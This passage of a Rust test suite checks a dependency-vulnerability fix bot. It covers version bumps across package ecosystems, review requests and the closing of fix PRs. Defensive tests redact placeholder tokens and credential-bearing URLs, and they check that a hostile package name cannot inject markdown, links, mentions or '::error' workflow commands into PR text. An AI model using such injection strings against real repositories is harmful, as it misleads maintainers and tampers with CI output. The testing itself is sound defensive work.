            full_name: "o/r".into(),
            default_branch: "main".into(),
            archived: false,
            fork: false,
            private: false,
            has_issues: true,
            can_push: None,
        };
        let (gh, finish) = mock(vec![]);
        run(&gh, &mut state, &[("o/r".into(), repo)].into(), &cfg(false, &[])).await.unwrap();
        assert!(finish().is_empty());
        assert_eq!(state.findings["k"].note.as_deref(), Some("No fixed release is published yet."));
    }

    #[test]
    fn redacts_tokens() {
        assert_eq!(redact("fatal: https://x-access-token:ghp_abc@github.com/a/b"), "fatal: https://***@github.com/a/b");
    }

    #[test]
    fn requirements_bump_keeps_markers() {
        let c = "Django==4.2.1 ; python_version > '3'\nflask==2.0.0\nrequests_toolbelt==0.9.1  # pinned\n";
        let out = bump_requirements(c, "requests-toolbelt", &["0.9.1".into()], "1.0.0");
        assert_eq!(out, "Django==4.2.1 ; python_version > '3'\nflask==2.0.0\nrequests_toolbelt==1.0.0  # pinned\n");
        assert!(bump_requirements(c, "django", &["4.2.1".into()], "4.2.9").starts_with("Django==4.2.9 ;"));
        assert_eq!(bump_requirements("Django == 4.2.1 # x\n", "django", &["4.2.1".into()], "4.2.9"), "Django == 4.2.9 # x\n");
    }

    #[test]
    fn package_json_direct_and_override() {
        let d = tempfile::tempdir().unwrap();
        let p = d.path().join("package.json");
        std::fs::write(&p, "{\n  \"name\": \"x\",\n  \"dependencies\": {\n    \"undici\": \"^5.0.0\"\n  }\n}\n").unwrap();
        edit_package_json(&p, "undici", "5.29.1", None, &["overrides"]).unwrap();
        edit_package_json(&p, "minimist", "1.2.8", None, &["pnpm", "overrides"]).unwrap();
        let v: Value = serde_json::from_str(&std::fs::read_to_string(&p).unwrap()).unwrap();
        assert_eq!(v["dependencies"]["undici"], "^5.29.1");
        assert_eq!(v["pnpm"]["overrides"]["minimist"], "^1.2.8");
        assert!(std::fs::read_to_string(&p).unwrap().starts_with("{\n  \"name\""));
    }

    #[test]
    fn ci_verdicts() {
        let ok = json!({"status":"completed","conclusion":"success"});
        let bad = json!({"status":"completed","conclusion":"failure"});
        let pending = json!({"status":"in_progress"});
        assert_eq!(ci_verdict(std::slice::from_ref(&ok), &[], false), Some(true));
        assert_eq!(ci_verdict(&[ok.clone(), bad], &[], false), Some(false));
        assert_eq!(ci_verdict(&[ok, pending], &[], false), None);
        assert_eq!(ci_verdict(&[], &[], false), None);
        assert_eq!(ci_verdict(&[], &[], true), Some(true));
        assert_eq!(ci_verdict(&[], &[json!({"state":"pending"})], false), None);
    }

    #[tokio::test]
    async fn never_requests_review_from_pr_author() {
        let (gh, finish) = mock(vec![]);
        let pr = serde_json::json!({"number": 6, "user": {"login": "alice", "type": "User"}, "requested_reviewers": []});
        let cfg = FixCfg {
            dry_run: false,
            auto_merge: false,
            merge_without_checks: false,
            reviewers: vec!["alice".into()],
            assignees: vec![],
            packages: vec![],
            max_repos: 1,
            max_attempts: 1,
            max_groups_per_repo: 1,
            workdir: PathBuf::new(),
            branch: "fix".into(),
            bot_authored_only: true,
            close_legacy_prs: false,
            build_budget: BUILD_BUDGET,
            max_go: None,
        };
        assert!(assign_review(&gh, "o/r", &pr, "abc", &cfg).await.is_err());
        assert!(finish().is_empty());
    }

    #[tokio::test]
    async fn review_is_requested_for_a_new_head_only_and_must_be_accepted() {
        let pr = json!({"number": 1, "user": {"login": "vuln-sentinel-fix-bot[bot]"}, "requested_reviewers": []});
        let cfg = FixCfg { bot_authored_only: true, ..cfg(false, &["dennislee928"]) };
        let reviewed = json_response(r#"[{"user":{"login":"dennislee928"},"state":"APPROVED","commit_id":"abc"}]"#, "");
        // Already reviewed at this head: nothing is requested.
        let (gh, finish) = mock(vec![reviewed.clone()]);
        assign_review(&gh, "o/r", &pr, "abc", &cfg).await.unwrap();
        assert_eq!(finish().len(), 1);
        // The head moved on, and GitHub answers without the reviewer: an error.
        let (gh, finish) = mock(vec![reviewed, json_response(r#"{"requested_reviewers":[]}"#, "")]);
        let e = assign_review(&gh, "o/r", &pr, "def", &cfg).await.unwrap_err().to_string();
        assert!(e.contains("did not accept"), "{e}");
        assert!(finish()[1].starts_with("POST /repos/o/r/pulls/1/requested_reviewers "));
    }

    fn gated_repo(name: &str) -> (String, Repo) {
        let repo = Repo {
            full_name: name.into(),
            default_branch: "main".into(),
            archived: false,
            fork: false,
            private: false,
            has_issues: true,
            can_push: None,
        };
        (name.into(), repo)
    }

    const GATE: &str = r#"[{"type":"pull_request","parameters":{"required_approving_review_count":1}}]"#;

    #[tokio::test]
    async fn an_ungated_repository_is_reported_and_takes_no_place() {
        let mut state = State::default();
        state.findings.insert("a".into(), tracked("o/a", Status::Open, 0));
        state.findings.insert("b".into(), tracked("o/b", Status::Open, 0));
        let dir = tempfile::tempdir().unwrap();
        let cfg = FixCfg { bot_authored_only: true, workdir: dir.path().into(), ..cfg(false, &["dennislee928"]) };
        let unreviewed = r#"[{"type":"pull_request","parameters":{"required_approving_review_count":0}}]"#;
        // o/b is reached although max_repos is 1; its PR lookup then fails.
        let (gh, finish) = mock(vec![json_response(unreviewed, ""), json_response(GATE, "")]);
        let stats = run(&gh, &mut state, &[gated_repo("o/a"), gated_repo("o/b")].into(), &cfg).await.unwrap();
        assert_eq!((stats.errors, stats.prs_opened), (2, 0));
        let requests = finish();
        assert!(requests[1].starts_with("GET /repos/o/b/rules/branches/main "), "{requests:?}");
        assert!(requests[2].starts_with("GET /repos/o/b/pulls?"), "{requests:?}");
    }

    #[tokio::test]
    async fn a_persons_fix_pr_is_left_alone_unless_asked() {
        let dir = tempfile::tempdir().unwrap();
        let theirs = r#"[{"number":9,"user":{"login":"dennislee928","type":"User"}}]"#;
        let mut note = String::new();
        // The last case: the note is there already, and only the PR is closed.
        for (close, writes, noted) in [(false, 0, false), (true, 2, false), (true, 1, true)] {
            let mut state = State::default();
            state.findings.insert("a".into(), tracked("o/a", Status::Open, 0));
            let cfg = FixCfg { bot_authored_only: true, close_legacy_prs: close, workdir: dir.path().into(), ..cfg(false, &["x"]) };
            let mut replies = vec![json_response(GATE, ""), json_response(theirs, "")];
            if close {
                let there = if noted { json!([{"body": note}]).to_string() } else { "[]".into() };
                replies.push(json_response(&there, ""));
            }
            replies.extend(std::iter::repeat_n(json_response("{}", ""), writes));
            let (mut gh, finish) = mock(replies);
            gh.git = Some(format!("file://{}/none", dir.path().display()));
            run(&gh, &mut state, &[gated_repo("o/a")].into(), &cfg).await.unwrap();
            let requests = finish();
            assert_eq!(requests.iter().filter(|r| !r.starts_with("GET ")).count(), writes, "{requests:?}");
            if let Some(post) = requests.iter().find(|r| r.starts_with("POST ")) {
                note = posted(post);
            }
        }
    }

    #[tokio::test]
    async fn the_app_needs_a_reviewer() {
        let (gh, finish) = mock(vec![]);
        let cfg = FixCfg { bot_authored_only: true, ..cfg(false, &[]) };
        assert!(run(&gh, &mut State::default(), &HashMap::new(), &cfg).await.is_err());
        finish();
    }

    #[tokio::test]
    async fn a_removed_review_request_is_not_repeated_for_the_same_head() {
        let mut t = tracked("o/r", Status::FixProposed, 0);
        t.pr = Some(PrRef { number: 1, url: String::new(), auto_merge: false, review_asked: None });
        let mut state = State::default();
        state.findings.insert("k".into(), t);
        // The owner removed the request: the PR lists nobody.
        let pr = json!({"number": 1, "user": {"login": "app"}, "requested_reviewers": []});
        let accepted = json_response(r#"{"requested_reviewers":[{"login":"owner"}]}"#, "");
        let cfg = cfg(false, &["owner"]);
        let (gh, finish) = mock(vec![json_response("[]", ""), accepted.clone(), json_response("[]", ""), accepted]);
        for head in ["abc", "abc", "def"] {
            request_review_once(&gh, &mut state, "o/r", &pr, head, &cfg).await.unwrap();
        }
        assert_eq!(finish().len(), 4);
    }

    #[test]
    fn two_majors_in_a_requirements_file_stay_two_majors() {
        let c = "django==3.2.0 ; python_version < \"3.8\"\ndjango==4.2.0 ; python_version >= \"3.8\"\n";
        let low = bump_requirements(c, "django", &["3.2.0".into()], "3.2.25");
        assert_eq!(low, c.replace("3.2.0", "3.2.25"));
        let both = bump_requirements(&low, "django", &["4.2.0".into()], "4.2.9");
        assert_eq!(both, low.replace("4.2.0", "4.2.9"));
        // A second, newer pin of the same major is not downgraded.
        let same = "a==1.1\na==1.9\n";
        assert_eq!(bump_requirements(same, "a", &["1.1".into(), "1.9".into()], "1.5"), "a==1.5\na==1.9\n");
    }

    #[test]
    fn majors_may_neither_appear_nor_collapse() {
        let set = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<BTreeSet<_>>();
        assert!(same_lines(&set(&["3", "4"]), &set(&["3", "4"])));
        assert!(!same_lines(&set(&["3", "4"]), &set(&["4"])));
        assert!(!same_lines(&set(&["3"]), &set(&["3", "4"])));
    }

    #[test]
    fn resolvers_are_bounded_to_the_major() {
        let line = |kind| resolver_commands(kind, "p", "2.4.1").iter().map(|c| c.join(" ")).collect::<Vec<_>>();
        assert_eq!(line("poetry"), ["update --lock p", "add --lock p>=2.4.1,<3"]);
        assert_eq!(line("uv"), ["lock --upgrade-package p==2.4.1", "add --no-sync p>=2.4.1,<3"]);
        assert_eq!(line("bundler"), ["lock --update p --minor --strict"]);
    }

    #[test]
    fn the_app_authors_its_own_commits() {
        assert_eq!(commit_identity(true), ("vuln-sentinel-fix-bot[bot]", "358770742+vuln-sentinel-fix-bot[bot]@users.noreply.github.com"));
    }

    #[test]
    fn upgrades_stay_within_the_installed_major() {
        let t = |version: &str, fixed: &str, id: &str| {
            let mut t = tracked("o/r", Status::Open, 0);
            (t.finding.version, t.finding.fixed, t.finding.vuln_id) = (version.into(), Some(fixed.into()), id.into());
            t.finding.ecosystem = "npm".into();
            t
        };
        let items = [t("1.2.0", "1.2.9", "a"), t("2.0.0", "2.1.0", "b"), t("1.2.0", "3.0.0", "c"), t("0.3.1", "0.4.0", "d")];
        let (groups, unfixable, majors) = groups_for("o/r", &items.iter().collect::<Vec<_>>(), 3, false);
        let mut got: Vec<(&str, &str)> = groups.iter().map(|g| (g.line.as_str(), g.target.as_str())).collect();
        got.sort();
        assert_eq!(got, [("1", "1.2.9"), ("2", "2.1.0")]);
        assert!(unfixable.is_empty());
        assert_eq!(majors.len(), 2);

        // An override for one of several majors is limited to it, and a direct
        // dependency on another major is left alone.
        let d = tempfile::tempdir().unwrap();
        let p = d.path().join("package.json");
        std::fs::write(&p, r#"{"dependencies":{"p":"^2.0.0"}}"#).unwrap();
        edit_package_json(&p, "p", "1.2.9", Some("1"), &["overrides"]).unwrap();
        let v: Value = serde_json::from_str(&std::fs::read_to_string(&p).unwrap()).unwrap();
        assert_eq!((v["dependencies"]["p"].as_str(), v["overrides"]["p@^1"].as_str()), (Some("^2.0.0"), Some("^1.2.9")));
    }

    #[test]
    fn a_fixer_error_is_never_committed() {
        // The Go guard bails *after* `go get` rewrote go.mod: the vulnerable version is gone
        // and files changed, but the error must still win.
        assert_eq!(outcome(false, true, true, false), Outcome::Revert);
        assert_eq!(outcome(false, true, true, true), Outcome::Revert);
        assert_eq!(outcome(false, true, false, true), Outcome::Revert);
        assert_eq!(outcome(true, true, true, false), Outcome::Commit);
        assert_eq!(outcome(true, true, false, true), Outcome::AlreadyFixed);
        assert_eq!(outcome(true, true, false, false), Outcome::Revert);
        assert_eq!(outcome(true, false, true, true), Outcome::Revert);
    }

    #[test]
    fn go_directive_detects_toolchain_raise() {
        let before = go_directive("module x\n\ngo 1.21\n\nrequire a v1\n").unwrap();
        let after = go_directive("module x\n\ngo 1.26.0\n\ntoolchain go1.26.0\n").unwrap();
        assert_eq!((before.as_str(), after.as_str()), ("1.21", "1.26.0"));
        assert_eq!(cmp_versions(&after, &before), Ordering::Greater);
        assert_eq!(go_directive("module x\n"), None);
        assert!(go_rise(Some(&before), Some(&after), None).is_err());
        assert!(go_rise(Some(&before), Some(&after), Some("1.25")).is_err());
        assert!(go_rise(Some(&before), Some(&after), Some("1.26")).is_ok());
    }

    /// The comment a request posts.
    fn posted(request: &str) -> String {
        let body: Value = serde_json::from_str(request.split_once("\r\n\r\n").unwrap().1).unwrap();
        body["body"].as_str().unwrap().to_string()
    }

    #[tokio::test]
    async fn the_note_on_an_emptied_fix_pr_is_posted_once() {
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("requirements.txt", "p==1.0.0\n")]);
        let handed = root.path().join("handed");
        let base_sha = git(&remote, &["rev-parse", "main"]).trim().to_string();
        Bundle { base_sha, ..Default::default() }.write(&handed, "o/r").unwrap();
        let open_pr = r#"[{"number":5,"user":{"type":"Bot"},"head":{"sha":"h"}}]"#;
        let run = |there: String, writes: usize| {
            let mut replies = vec![json_response(open_pr, ""), json_response(&there, "")];
            replies.extend(std::iter::repeat_n(json_response("{}", ""), writes));
            let (root, handed) = (root.path(), &handed);
            async move { stage_run(root, &mut open_in(&["requirements.txt"]), Stage::Push(handed), replies).await.1 }
        };
        let first = run("[]".into(), 2).await;
        let note = posted(&first[2]);
        // The close failed last run, after the comment was taken.
        let second = run(json!([{"body": note}]).to_string(), 1).await;
        assert!(second.len() == 3 && second[2].starts_with("PATCH /repos/o/r/pulls/5 "), "{second:?}");
    }

    /// `fix-build` with `slow` fixers and twelve seconds: the steps handed over, as
    /// (package, whether it has changes), and the packages left unfinished.
    async fn built_in_time(slow: &'static [(&'static str, u64)]) -> (Vec<(String, bool)>, Vec<String>) {
        let root = tempfile::tempdir().unwrap();
        seeded(root.path(), &[("requirements.txt", "a==1.0.0\nb==1.0.0\nc==1.0.0\n")]);
        let built = root.path().join("built");
        let (mut gh, finish) = mock(vec![]);
        gh.git = Some(format!("file://{}", root.path().display()));
        let cfg =
            FixCfg { workdir: root.path().join("work"), max_groups_per_repo: 10, build_budget: Duration::from_secs(12), ..cfg(false, &[]) };
        SLOW.set(Some(slow));
        let stats = run_stage(&gh, &mut open_packages(&["a", "b", "c"]), &one_repo(), &cfg, Stage::Build(&built)).await.unwrap();
        SLOW.set(None);
        assert_eq!(stats.errors, 0);
        finish();
        let bundle = Bundle::read(&built, "o/r").unwrap();
        let package = |key: &str| key.rsplit('|').next().unwrap().to_string();
        let steps = bundle.steps.iter().map(|s| (package(&s.key), !s.files.is_empty())).collect();
        (steps, bundle.unfinished.iter().map(|(key, ..)| package(key)).collect())
    }

    #[tokio::test]
    async fn a_fixer_that_hangs_is_cut_off_and_what_finished_is_handed_over() {
        // It had nearly all the time: failed, so that it does not come first forever.
        // What it had written by then, to later upgrades too, is not handed over.
        HALFWAY.set(Some("a==1.0.1\nb==1.0.1\nc==1.0.1\n"));
        let (steps, unfinished) = built_in_time(&[("b", 600)]).await;
        HALFWAY.set(None);
        assert_eq!(steps, [("a".to_string(), true), ("b".to_string(), false)]);
        assert_eq!(unfinished, ["b", "c"]);
        // One that only got what was left over was not reached, and uses no attempt.
        let (steps, unfinished) = built_in_time(&[("a", 8), ("b", 600)]).await;
        assert_eq!(steps, [("a".to_string(), true)]);
        assert_eq!(unfinished, ["b", "c"]);
    }

    #[tokio::test]
    async fn an_open_pr_loses_nothing_the_fix_job_did_not_finish() {
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("requirements.txt", "a==1.0.0\nb==1.0.0\n")]);
        let base_sha = git(&remote, &["rev-parse", "main"]).trim().to_string();
        let handed = root.path().join("handed");
        let open_pr = r#"[{"number":5,"user":{"type":"Bot"},"head":{"sha":"h"}}]"#;
        let id = |p: &str| (format!("o/r|PyPI|{p}"), "1".to_string(), "requirements.txt".to_string());
        let step = |p: &str, content: Option<&str>| {
            let (key, line, file) = id(p);
            let files = content.map(|c| (file.clone(), Some(c.as_bytes().to_vec()))).into_iter().collect();
            Step { key, line, file, files }
        };
        let proposed = |attempts: u32| {
            let mut state = open_packages(&["a", "b"]);
            for t in state.findings.values_mut() {
                (t.status, t.fix_attempts) = (Status::FixProposed, attempts);
            }
            state
        };
        let upgraded = "a==1.0.1\nb==1.0.0\n";
        // Nothing was finished, or only part: the PR is neither closed nor rebuilt.
        for (steps, unfinished) in [(vec![], vec![id("a"), id("b")]), (vec![step("a", Some(upgraded))], vec![id("b")])] {
            Bundle { base_sha: base_sha.clone(), steps, unfinished, ..Default::default() }.write(&handed, "o/r").unwrap();
            let mut state = proposed(1);
            let replies = vec![json_response(open_pr, ""), json_response("[]", ""), json_response("{}", "")];
            let (stats, requests) = stage_run(root.path(), &mut state, Stage::Push(&handed), replies).await;
            assert_eq!((stats.errors, requests.len()), (0, 3), "{requests:?}");
            assert!(posted(&requests[2]).contains("- `b` to `1.0.1` in `requirements.txt`"), "{requests:?}");
            assert!(git(&remote, &["branch", "--list", "fix"]).is_empty(), "pushed");
            assert!(state.findings.values().all(|t| t.status == Status::FixProposed && t.fix_attempts == 1), "{state:?}");
            let line = |p: &str| stats.report.iter().find(|l| l.contains(&format!(" `{p}` to "))).cloned().unwrap_or_default();
            assert!(line("b").ends_with(": `not finished before the deadline`"), "{:?}", stats.report);
            // One that was made reached no pull request.
            assert!(
                line("a").is_empty()
                    || line("a").ends_with(": `not finished before the deadline`")
                    || line("a").ends_with(": made, but not published"),
                "{:?}",
                stats.report
            );
        }
        // One that never finishes leaves the PR at the limit, and the rest is rebuilt.
        let steps = vec![step("a", Some(upgraded)), step("b", None)];
        Bundle { base_sha, steps, unfinished: vec![id("b")], ..Default::default() }.write(&handed, "o/r").unwrap();
        let mut state = proposed(2);
        stage_run(root.path(), &mut state, Stage::Push(&handed), vec![json_response(open_pr, "")]).await;
        assert_eq!(git(&remote, &["show", "fix:requirements.txt"]), upgraded);
        let of = |p: &str| state.findings.values().find(|t| t.finding.package == p).unwrap();
        assert_eq!((of("b").status, of("b").fix_attempts), (Status::Open, 3));
        assert!(of("b").note.as_deref().is_some_and(|n| n.contains("does not finish in time")), "{state:?}");
    }

    #[tokio::test]
    async fn an_upgrade_that_came_with_another_ones_step_is_not_unfinished() {
        let go_mod = |a: &str, b: &str| format!("module m\n\ngo 1.22\n\nrequire (\n\texample.com/a v{a}\n\texample.com/b v{b}\n)\n");
        let root = tempfile::tempdir().unwrap();
        let (remote, _) = seeded(root.path(), &[("go.mod", &go_mod("1.0.0", "1.0.0"))]);
        let base_sha = git(&remote, &["rev-parse", "main"]).trim().to_string();
        let mut state = State::default();
        for package in ["example.com/a", "example.com/b"] {
            let mut t = tracked("o/r", Status::FixProposed, 1);
            t.finding.package = package.into();
            state.findings.insert(t.finding.key(), t);
        }
        let both = go_mod("1.0.1", "1.0.1");
        let step = Step {
            key: "o/r|Go|example.com/a".into(),
            line: "1".into(),
            file: "go.mod".into(),
            files: vec![("go.mod".into(), Some(both.clone().into_bytes()))],
        };
        let unfinished = vec![("o/r|Go|example.com/b".into(), "1".into(), "go.mod".into())];
        let handed = root.path().join("handed");
        Bundle { base_sha, steps: vec![step], unfinished, ..Default::default() }.write(&handed, "o/r").unwrap();
        let open_pr = r#"[{"number":5,"user":{"type":"Bot"},"head":{"sha":"h"}}]"#;
        stage_run(root.path(), &mut state, Stage::Push(&handed), vec![json_response(open_pr, "")]).await;
        assert_eq!(git(&remote, &["show", "fix:go.mod"]), both);
    }

    /// One pull request of the App, as `tidy_prs` finds it after a run that has
    /// no state. Returns what was written.
    async fn tidied(case: Tidy) -> Vec<String> {
        use crate::github::tests::mock_with;
        // No version at all: the file no longer names the package.
        let lock = |versions: &str| {
            let source = "registry+https://github.com/rust-lang/crates.io-index";
            let package = |v| format!("[[package]]\nname = \"serde_json\"\nversion = \"{v}\"\nsource = \"{source}\"\n");
            format!("version = 3\n{}", versions.split(',').filter(|v| !v.is_empty()).map(package).collect::<String>())
        };
        let text = |t: String| format!("HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{t}", t.len());
        let pr = json!([{"number": 16, "node_id": "PR_16", "auto_merge": {}, "user": {"login": case.author},
            "head": {"ref": case.branch, "sha": "h", "repo": {"full_name": "o/r"}}, "base": {"ref": "main"}}]);
        let message = if case.by_hand { "merge main".into() } else { format!("fix(deps): bump\n\n{APP_TRAILER}") };
        let compared = json!({"merge_base_commit": {"sha": "b"}, "total_commits": case.total,
            "files": [{"filename": case.file}], "commits": [{"commit": {"message": message}}]});
        let (gh, finish) = mock_with(move |request| {
            if request.starts_with("GET /repos/o/r/pulls?state=open") {
                json_response(&pr.to_string(), "")
            } else if request.starts_with("GET /repos/o/r/compare/main...h ") {
                json_response(&compared.to_string(), "")
            } else if request.contains("?ref=b ") {
                text(lock(case.before))
            } else if request.contains("?ref=h ") {
                text(lock(case.after))
            } else if request.contains("?ref=main ") {
                text(lock(case.main))
            } else if request.starts_with("GET /repos/o/r/issues/16/comments?") {
                json_response(&json!(case.said.map(|body| json!({"body": body})).into_iter().collect::<Vec<_>>()).to_string(), "")
            } else {
                json_response(r#"{"data":{}}"#, "")
            }
        });
        let repos = [Repo { full_name: "o/r".into(), default_branch: "main".into(), ..one_repo().remove("o/r").unwrap() }];
        tidy_prs(&gh, &repos, &FixCfg { bot_authored_only: true, ..cfg(false, &[]) }).await;
        finish().into_iter().filter(|r| !r.starts_with("GET ")).collect()
    }

    #[derive(Clone, Copy)]
    struct Tidy {
        author: &'static str,
        branch: &'static str,
        by_hand: bool,
        total: u64,
        file: &'static str,
        before: &'static str,
        after: &'static str,
        main: &'static str,
        said: Option<&'static str>,
    }

    /// Snow-talk's pull request 16: the same change was merged by hand.
    const MERGED_BY_HAND: Tidy = Tidy {
        author: BOT_LOGIN,
        branch: "fix",
        by_hand: false,
        total: 1,
        file: "Cargo.lock",
        before: "1.0.154",
        after: "1.0.157",
        main: "1.0.157",
        said: None,
    };

    #[tokio::test]
    async fn a_fix_pr_with_nothing_left_to_bring_is_closed() {
        for main in ["1.0.157", "1.0.160", "2.0.0"] {
            let wrote = tidied(Tidy { main, ..MERGED_BY_HAND }).await;
            let [off, said, closed] = wrote.as_slice() else { panic!("{main}: {wrote:?}") };
            assert!(off.contains("disablePullRequestAutoMerge") && off.contains("PR_16"), "{off}");
            assert!(said.starts_with("POST /repos/o/r/issues/16/comments ") && posted(said) == DONE_NOTE, "{said}");
            assert!(closed.starts_with("PATCH /repos/o/r/pulls/16 ") && closed.contains("closed"), "{closed}");
        }
    }

    #[tokio::test]
    async fn a_fix_pr_that_still_brings_something_stays_with_auto_merge_off() {
        for case in [
            // Not merged, or merged at less than what the pull request brings.
            Tidy { main: "1.0.154", ..MERGED_BY_HAND },
            Tidy { main: "1.0.155", ..MERGED_BY_HAND },
            // The old version is still there beside the new one.
            Tidy { main: "1.0.154,1.0.157", ..MERGED_BY_HAND },
            // It changes no dependency that can be read.
            Tidy { file: "package.json", ..MERGED_BY_HAND },
            Tidy { before: "1.0.157", ..MERGED_BY_HAND },
            // Not the fix branch.
            Tidy { branch: "other", ..MERGED_BY_HAND },
        ] {
            let wrote = tidied(case).await;
            assert!(wrote.len() == 1 && wrote[0].contains("disablePullRequestAutoMerge"), "{wrote:?}");
        }
        assert!(tidied(Tidy { author: "dennislee928", ..MERGED_BY_HAND }).await.is_empty(), "a person's");
    }

    #[tokio::test]
    async fn a_fix_pr_stays_while_main_holds_a_version_it_would_have_replaced() {
        for (before, after, main) in [
            // Two versions become one, and main has neither of the two.
            ("1.0.154,1.0.157", "1.0.157", "1.0.155"),
            // A new major, and main moved only within the old one.
            ("1.4.0", "2.0.0", "1.5.0"),
            // Main has the new version and still an old one beside it.
            ("1.0.154", "1.0.157", "1.0.155,1.0.157"),
        ] {
            let wrote = tidied(Tidy { before, after, main, ..MERGED_BY_HAND }).await;
            assert!(wrote.len() == 1 && wrote[0].contains("disablePullRequestAutoMerge"), "{main}: {wrote:?}");
        }
    }

    /// The pin may have moved into an included file, or become a range.
    #[tokio::test]
    async fn a_fix_pr_stays_when_main_no_longer_says_which_version_it_has() {
        let wrote = tidied(Tidy { main: "", ..MERGED_BY_HAND }).await;
        assert!(wrote.len() == 1 && wrote[0].contains("disablePullRequestAutoMerge"), "{wrote:?}");
    }

    #[tokio::test]
    async fn a_newer_line_the_fix_pr_leaves_alone_does_not_hold_it_open() {
        let wrote = tidied(Tidy { before: "1.0.154,2.0.0", after: "1.0.157,2.0.0", main: "1.0.160,2.0.0", ..MERGED_BY_HAND }).await;
        assert!(wrote.len() == 3 && wrote[2].contains("closed"), "{wrote:?}");
    }

    #[tokio::test]
    async fn a_fix_pr_holding_someone_elses_commit_is_left_open_and_told_once() {
        for case in [Tidy { by_hand: true, ..MERGED_BY_HAND }, Tidy { total: 300, ..MERGED_BY_HAND }] {
            let wrote = tidied(case).await;
            assert!(wrote.len() == 2 && posted(&wrote[1]) == HELD_NOTE, "{wrote:?}");
            let again = tidied(Tidy { said: Some(HELD_NOTE), ..case }).await;
            assert_eq!(again.len(), 1, "{again:?}");
        }
    }

    #[tokio::test]
    async fn the_push_stage_takes_a_raised_go_directive_only_up_to_the_version_set() {
        for (max_go, taken) in [(None, false), (Some("1.25"), false), (Some("1.26"), true)] {
            let root = tempfile::tempdir().unwrap();
            let gomod = |go: &str, v: &str| format!("module m\n\ngo {go}\n\nrequire example.com/a v{v}\n");
            let (remote, _) = seeded(root.path(), &[("go.mod", &gomod("1.25.0", "1.0.0"))]);
            let base_sha = git(&remote, &["rev-parse", "main"]).trim().to_string();
            let mut t = tracked("o/r", Status::Open, 0);
            t.finding.package = "example.com/a".into();
            let mut state = State::default();
            state.findings.insert(t.finding.key(), t);
            let step = Step {
                key: "o/r|Go|example.com/a".into(),
                line: "1".into(),
                file: "go.mod".into(),
                files: vec![("go.mod".into(), Some(gomod("1.26.0", "1.0.1").into_bytes()))],
            };
            let handed = root.path().join("handed");
            Bundle { base_sha, steps: vec![step], ..Default::default() }.write(&handed, "o/r").unwrap();
            let (mut gh, finish) = mock(if taken { opened_pr() } else { vec![json_response("[]", "")] });
            gh.git = Some(format!("file://{}", root.path().display()));
            let cfg = FixCfg { workdir: root.path().join("work"), max_go: max_go.map(str::to_string), ..cfg(false, &[]) };
            run_stage(&gh, &mut state, &one_repo(), &cfg, Stage::Push(&handed)).await.unwrap();
            finish();
            assert_eq!(!git(&remote, &["branch", "--list", "fix"]).is_empty(), taken, "{max_go:?}");
        }
    }

    #[test]
    fn a_summary_line_holds_no_address() {
        let why = "refused: entry \"x\": from https://user:pw@npm.secret.example/x.tgz\nand git@git.secret.example:o/x.git";
        let line = report_line("o/r", "`p`", Some(why), false);
        assert!(!line.contains("secret") && !line.contains("pw") && !line.contains('\n'), "{line}");
        assert!(line.contains("refused: entry \"x\": from (address) and (address)"), "{line}");
        assert_eq!(report_line("o/r", "`p`", None, true), "- `o/r` `p`: made, but not published");
        assert!(report_line("o/r", "`p`", None, false).contains("a later upgrade undid it"));
    }

    #[test]
    fn nothing_handed_over_is_rendered_or_ends_a_line() {
        use crate::model::{outside_code, HOSTILE};
        let clean = |text: &str| {
            let shown = outside_code(text);
            for bad in ["<", "](", "www.", "@someone", "::error"] {
                assert!(!shown.contains(bad), "{bad} in {shown}");
            }
        };
        let group = Group {
            key: "k".into(),
            line: String::new(),
            ecosystem: "npm".into(),
            package: HOSTILE.into(),
            target: HOSTILE.into(),
            files: BTreeMap::new(),
            vulns: 1,
            severity: "HIGH",
        };
        let upgrade = upgrade_label(&group, HOSTILE);
        let line = report_line("o/r", &upgrade, Some(HOSTILE), false);
        let note = needs_person(HOSTILE, HOSTILE);
        for text in [&line, &note] {
            assert!(!text.contains(['\n', '\r']), "{text}");
            clean(text);
        }
        let long = "y".repeat(10_000);
        assert!(report_line("o/r", "`p`", Some(&long), false).len() < 400);
        assert!(needs_person(&long, &long).len() < 700);
        assert_eq!(code(" \n "), "`?`");
        let message = commit_message(&group, HOSTILE);
        assert_eq!(message.lines().count(), 3, "{message}");

        let mut t = tracked("o/r", Status::FixProposed, 0);
        t.finding.package = HOSTILE.into();
        t.finding.fixed = Some(HOSTILE.into());
        t.pr = Some(PrRef { number: 1, url: String::new(), auto_merge: false, review_asked: None });
        let mut major = tracked("o/r", Status::Open, 0);
        (major.finding.package, major.finding.version, major.finding.vuln_id) = (HOSTILE.into(), HOSTILE.into(), "Y".into());
        major.finding.fixed = Some(format!("2.0.0 {HOSTILE}"));
        let (_, _, majors) = groups_for("o/r", &[&major], 3, false);
        major.note = majors.into_iter().next().map(|(_, note)| note);
        let mut state = State::default();
        state.findings.insert("a".into(), t);
        state.findings.insert("b".into(), major);
        let (_, body) = pr_text(&state, "o/r", 1, false, &BTreeSet::from([HOSTILE.to_string()]));
        assert!(body.contains("**Not fixed here (major upgrades):**"), "{body}");
        clean(&body);
        // A pipe would add a column.
        let row = body.lines().find(|l| l.ends_with("| 1 |")).unwrap();
        assert_eq!(row.matches('|').count(), 5, "{row}");
    }

    #[test]
    fn only_what_npm_changed_stays_changed_in_a_lock_file() {
        let entry = |v: &str, more: Value| {
            let mut e =
                json!({"version": v, "resolved": format!("https://registry.npmjs.org/n/-/n-{v}.tgz"), "integrity": format!("sha512-{v}")});
            for (k, value) in more.as_object().unwrap() {
                e[k] = value.clone();
            }
            e
        };
        let libc = json!({"libc": ["glibc"], "license": "MIT"});
        let before = json!({"name": "a", "lockfileVersion": 3, "packages": {
            "": {"name": "a"},
            "node_modules/p": entry("1.0.0", json!({})),
            "node_modules/native": entry("2.0.0", libc.clone()),
            "node_modules/x/node_modules/moved": entry("3.0.0", libc.clone()),
            "node_modules/tool": entry("4.0.0", json!({"dev": true, "libc": ["musl"]})),
        }});
        // What npm 10 writes: no `libc` anywhere, one entry hoisted, one no longer dev-only.
        let after = json!({"name": "a", "lockfileVersion": 3, "packages": {
            "": {"name": "a"},
            "node_modules/p": entry("1.0.1", json!({})),
            "node_modules/native": entry("2.0.0", json!({"license": "MIT"})),
            "node_modules/moved": entry("3.0.0", json!({"license": "MIT"})),
            "node_modules/tool": entry("4.0.0", json!({})),
        }});
        let dir = tempfile::tempdir().unwrap();
